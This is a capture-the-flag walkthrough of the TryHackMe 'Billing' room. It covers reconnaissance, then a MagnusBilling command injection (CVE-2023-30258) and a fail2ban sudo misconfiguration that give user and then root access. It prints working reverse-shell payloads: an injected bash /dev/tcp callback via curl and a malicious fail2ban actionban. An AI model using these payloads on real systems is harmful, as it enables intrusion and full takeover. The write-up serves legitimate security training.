---
Title: Billing
Description: Some mistakes can be costly
Link: https://tryhackme.com/room/billing
Topics:
  - privilege escalation
  - fail2ban
  - reverse-shell
  - sudo
Tools:
  - nmap
  - feroxbuster
  - Burp Suite
  - curl
THM Difficulty: Easy
THM Estimation: 60 minutes
---
#challenge
# Challenge
Gain a shell, find the way and escalate your privileges!

>[!Note] Note
>Bruteforcing is out of scope for this room.

# Questions
- [[#Challenge 1 - What is user.txt?|Challenge 1]] - What is user.txt?
- [[#Challenge 2 - What is root.txt?|Challenge 2]] - What is root.txt?

# Decoding the task
There is not much to decode. 
- "**Billing**" as the title - most likely refers to a billing application (creates invoices - think of as PDF file creation abuse).
- "**Some mistakes can be costly**." - someone has made mistakes (mis-configuration, files with credentials, etc...).
- "**Gain a shell, find the way and escalate your privileges!**" - it tells us how we need to approach the challenges.
- "**Bruteforcing is out of scope for this room.**" - also tells us to avoid brute forcing.

>[!Note] Attackbox
>This write-up assumes the TryHackMe provided attackbox is used, and therefore, the tools and wordlists from the machine is used. Should you use your own attackbox, then you will need to source the tools and wordlists yourself.

# Initial recon

>[!Note] Concept
>Perform recon on the target IP, identify ports, OS, application logic, etc...

## Identify the entry point host

>[!Tip] Setting a TARGET variable helps us so that we can use it later on, instead of typing the IP each time

```bash
TARGET=10.112.135.36
```

## Identify accessible ports
Run a simple `nmap`. This identifies 3 ports: 22, 80, and 3306.

```bash
nmap -sS $TARGET
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-05 20:05 UTC
Nmap scan report for ip-10-112-135-36.eu-central-1.compute.internal (10.112.135.36)
Host is up (0.00039s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql

Nmap done: 1 IP address (1 host up) scanned in 0.26 seconds
```

The default option does not scan all the ports. Running `nmap` with `-p-` may identify additional ports. In this case, it does: port 5038:

```bash
nmap -sS $TARGET -p-
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-05 20:06 UTC
Nmap scan report for ip-10-112-135-36.eu-central-1.compute.internal (10.112.135.36)
Host is up (0.00034s latency).
Not shown: 65531 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
5038/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 1.83 seconds
```

Now that we have a list of ports, identify the version behind each specific port:

```bash
nmap -sS -sV $TARGET -p 22,80,3306,5038
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-05 20:06 UTC
Nmap scan report for ip-10-112-135-36.eu-central-1.compute.internal (10.112.135.36)
Host is up (0.00047s latency).

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.2p1 Debian 2+deb12u6 (protocol 2.0)
80/tcp   open  http     Apache httpd 2.4.62 ((Debian))
3306/tcp open  mysql    MariaDB (unauthorized)
5038/tcp open  asterisk Asterisk Call Manager 2.10.6
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.29 seconds
```

**Conclusion:**
- There seems to be **Asterisk Call Manager 2.10.6** deployed.
- There is also port 80. That's the easiest one to start with.
## Investigating the port `80`
We've identified from the `nmap` that port `80` is reachable. Let's investigate it further:

Store the data into variables. It's easier to use and less chance of typing wrong IP address:

```bash
HTTP_PORT=80
URL=http://$TARGET:$HTTP_PORT
```

Check the root of the web server. It returns `302` and tells us to go to `/mbilling`:

```bash
curl -I $URL
HTTP/1.1 302 Found
Date: Sat, 05 Dec 2026 20:10:26 GMT
Server: Apache/2.4.62 (Debian)
Location: ./mbilling
Content-Type: text/html; charset=UTF-8
```

```bash
curl -I $URL/mbilling
HTTP/1.1 301 Moved Permanently
Date: Sat, 05 Dec 2026 20:11:00 GMT
Server: Apache/2.4.62 (Debian)
Location: http://10.112.135.36/mbilling/
Content-Type: text/html; charset=iso-8859-1
```

At this stage, we know the location: `http://10.112.135.36/mbilling/`. Let's look for `sitemap.xml` and `robots.txt` files:

```bash
curl -I $URL/sitemap.xml
HTTP/1.1 404 Not Found
Date: Sat, 05 Dec 2026 20:12:01 GMT
Server: Apache/2.4.62 (Debian)
Content-Type: text/html; charset=iso-8859-1
```

```bash
curl -i $URL/robots.txt
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 20:11:49 GMT
Server: Apache/2.4.62 (Debian)
Last-Modified: Wed, 27 Mar 2024 19:54:32 GMT
ETag: "25-614a9c67b132b"
Accept-Ranges: bytes
Content-Length: 37
Content-Type: text/plain


User-agent: *
Disallow: /mbilling/
```

## Search for directories
I use `feroxbuster`. Download it from Github and execute it:

```bash
#Create a directory to store the tool and the files
mkdir -p $HOME/challenge/feroxbuster

# Download and install the tool
curl -sL https://raw.githubusercontent.com/epi052/feroxbuster/main/install-nix.sh | bash -s $HOME/challenge/feroxbuster
```

The wordlist used:
```bash
WORDLIST=/usr/share/wordlists/dirb/big.txt 
```

Execute it. This will generate a file called `ferox.txt`:

```bash
./feroxbuster -u $URL -w $WORDLIST -x php,html,js,txt,bkp,bak,py,conf,enc,zip,gz -d 3 -o ferox.txt
```

Let's use a tool to make the output easier to read. It generates a tree view of the output:

```bash
# Change directory to $HOME/challenge
cd $HOME/challenge

# clone the project, but don't download all the files (if you haven't done it already in the previous step)
git clone --filter=blob:none --sparse https://github.com/narehvan/cyber-microtools.git

# change the directory to the project directory
cd $HOME/challenge/cyber-microtools/

# Download only the url2webtree_pretty
git sparse-checkout set url2webtree_pretty

# Assuming you ran the git command from $HOME/challenge
cd $HOME/challenge
cyber-microtools/url2webtree_pretty/url2_webtree_pretty.py feroxbuster/ferox.txt > feroxbuster/ferox_pretty.txt
```

```bash
cat feroxbuster/ferox_pretty.txt 
http://10.112.135.36/  [302, → ./mbilling]
├── mbilling/  [301, → /mbilling/]
│   ├── resources/  [301, → /mbilling/resources/]
│   │   ├── images/  [implied]
│   │   │   ├── help.png  [200]
│   │   │   ├── loading.gif  [200]
│   │   │   └── logo.ico  [200]
│   │   └── init.css  [200]
│   ├── archive  [301, → /mbilling/archive/]
│   ├── assets  [301, → /mbilling/assets/]
│   ├── blue-neptune.json  [200]
│   ├── cron.php  [200]
│   ├── fpdf  [301, → /mbilling/fpdf/]
│   ├── icons.js  [200]
│   ├── index.html  [200]
│   ├── index.php  [200]
│   ├── lib  [301, → /mbilling/lib/]
│   ├── LICENSE  [200]
│   ├── locale.js  [200]
│   └── tmp  [301, → /mbilling/tmp/]
├── index.php  [302, → ./mbilling]
└── robots.txt  [200]
```

There are several directories that we could be investigated. (specifically the ones that respond with `[200]`).
# Challenge 1 - What is user.txt?
## Finding the entry point
I've tried several methods:
- SQLi on the authentication page.
- Attempting to identify ways to abuse the `fpdf`.
- Attempting the `blue-neptune.json` and `blue-neptune`.
- Searching for other hidden files and directories using other wordlists.

This is what I settled down with: While investigating the port 80, I discovered:
- the application behind it is called "MagnusBilling".
- after 3 authentication attempts, it locks me out for few minutes (this will come handy later on).

From the "Title" on the HTML page, I can see the name of application.

```http
curl -i $URL/mbilling/
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 20:24:40 GMT
Server: Apache/2.4.62 (Debian)
Last-Modified: Tue, 27 Feb 2024 19:44:28 GMT
ETag: "7828-6126241111f00"
Accept-Ranges: bytes
Content-Length: 30760
Vary: Accept-Encoding
Content-Type: text/html

<!DOCTYPE HTML>
<html manifest="cache.appcache">
    <head>
        <meta content="IE=edge" http-equiv="X-UA-Compatible"/>
        <meta charset="utf-8"/>
        <meta content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no" name="viewport"/>
        <link href="resources/images/logo.ico" rel="shortcut icon" type="image/x-icon"/>
        <title>
            MagnusBilling
        </title>

```

After searching about "Magnus Billing" and reading the documentation, I decided to search for vulnerabilities it may already have exposed. I found one using `searchsploit magnus`

```bash
searchsploit magnus
-------------------------------------------------------- ---------------------------
 Exploit Title                                          |  Path
-------------------------------------------------------- ---------------------------
MagnusSolution magnusbilling 7.3.0 - Command Injection  | multiple/webapps/52170.txt
------------------------------------------------ -----------------------------------
Shellcodes: No Results
```

```bash
# Exploit Title: MagnusSolution magnusbilling 7.3.0 - Command Injection
# Date: 2024-10-26
# Exploit Author: CodeSecLab
# Vendor Homepage: https://github.com/magnussolution/magnusbilling7
# Software Link: https://github.com/magnussolution/magnusbilling7
# Version: 7.3.0
# Tested on: Centos
# CVE : CVE-2023-30258


# PoC URL for Command Injection

http://magnusbilling/lib/icepay/icepay.php?democ=testfile; id > /tmp/injected.txt

Result: This PoC attempts to inject the id command.

```

After searching on google, I found another link for the `CVE-2023-30258`. Both have a proof of concept that is worth trying out.

```
# CVE-2023-30258
https://github.com/MarkLee131/awesome-web-pocs/blob/main/CVE-2023-30258.md
```

## Attempting the proof of concept (PoC)
The PoC is referring to a specific endpoint: `lib/icepay/icepay.php`. This endpoint exists for us:

```bash
curl -I "$URL/mbilling/lib/icepay/icepay.php"
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 20:34:31 GMT
Server: Apache/2.4.62 (Debian)
Content-Type: text/html; charset=UTF-8
```

After several attempts, this is the reverse shell that let me access the webserver using `asterisk` user:

```bash
# Open a listern on the attack box
nc -lvnp 4444

# initiate the reverse shell
curl -G "$URL/mbilling/lib/icepay/icepay.php" --data-urlencode "democ=testfile; bash -c 'bash -i >& /dev/tcp/10.112.124.243/4444 0>&1' > /tmp/injected.txt"
```

## Stabilise the shell
Once on the webserver's shell, stabilise the shell:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
ctrl+z
stty raw -echo
fg
export TERM=xterm
```

## Look for the `user.txt` file

```bash
find / -name user.txt 2>/dev/null
/home/magnus/user.txt
cat /home/magnus/user.txt
```

BINGO! we have the first flag!
# Challenge 2 - What is root.txt?
Next step is to escalate privileges to `root` to be able to read the next file `root.txt`.
After several different approaches, I settled down with the `sudo -l` route:
- Looking for writable files
- crontab
- etc...

the `sudo -l` shows interesting entries: the 
- `(ALL) NOPASSWD: /usr/bin/fail2ban-client`
- `Defaults!/usr/bin/fail2ban-client !requiretty`

Both could be used for privilege escalation. Let's explore them:

```bash
sudo -l
Matching Defaults entries for asterisk on ip-10-112-135-36:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for asterisk:
    Defaults!/usr/bin/fail2ban-client !requiretty

User asterisk may run the following commands on ip-10-112-135-36:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

`fail2ban-client` is part of the https://github.com/fail2ban/fail2ban/. A bit of documentation reading.
Identify the version installed:

```bash
sudo /usr/bin/fail2ban-client --version
Fail2Ban v1.0.2
```

The `status` option shows the list of `jails`:

```bash
sudo /usr/bin/fail2ban-client status
Status
|- Number of jail:	8
`- Jail list:	ast-cli-attck, ast-hgc-200, asterisk-iptables, asterisk-manager, ip-blacklist, mbilling_ddos, mbilling_login, sshd
```

Listing the `actions` of the `mbilling_login`:
```
sudo /usr/bin/fail2ban-client get mbilling_login actions
The jail mbilling_login has the following actions:
iptables-allports
```

In short, the `fail2ban` has a list of jails (entry points that the fail2ban monitors to ban an IP address if the threshold configured reaches). For each jail, there are configured actions (think of it as the thresholds). In the case of the `mbilling_login`, if the authentication failure threshold is reached, the IP address from which the authentication requests were initiated will be jailed (banned). The ban is programmed to be for few minutes. 

## Finding a method for privilege escalation
After spending sometime reading documentation and attempting several different options, I found the one below. It sets an `actionban` when the `mbilling_login` jail is triggered. When it is triggered, the fail2ban will open a reverse shell. As the fail2ban is executed as `root`, the reverse shell will give me root access:

Why I chose the  `mbilling_login`? My assumption was that the  `mbilling_login` is related to the authentication on the web interface. Having access to it from the browser, would make it easy to trigger the failure and the hence the jail.

Setup the action ban command: (execute on the target machine)
```bash
sudo /usr/bin/fail2ban-client set mbilling_login action iptables-allports actionban "/bin/bash -c 'bash -i >& /dev/tcp/10.112.124.243/4441 0>&1'"
```

Start a lister on the attack box:
```bash
nc -lvnp 4441
```

Attempt to login 3 times to trigger the fail2ban's action on the mbilling_login page:

![[Failed_authentication_attempts.png]]

BINGO! we are root. Read the contents of the `root.txt` file to find the flag:

```bash
cd root
ls -ltra
cat root.txt
THM{33a...}
```

# Conclusion
- Weakness one was the CVE-2023-30258 vulnerability. The web application was not patched to include the fix. 
- Weakness two was to give very broad `sudo` permission to `/usr/bin/fail2ban-client`. If the user needs permission to `/usr/bin/fail2ban-client`, without a password, then give access to specific option of the command, rather than the full command.  For example only to `/usr/bin/fail2ban-client get` commands. 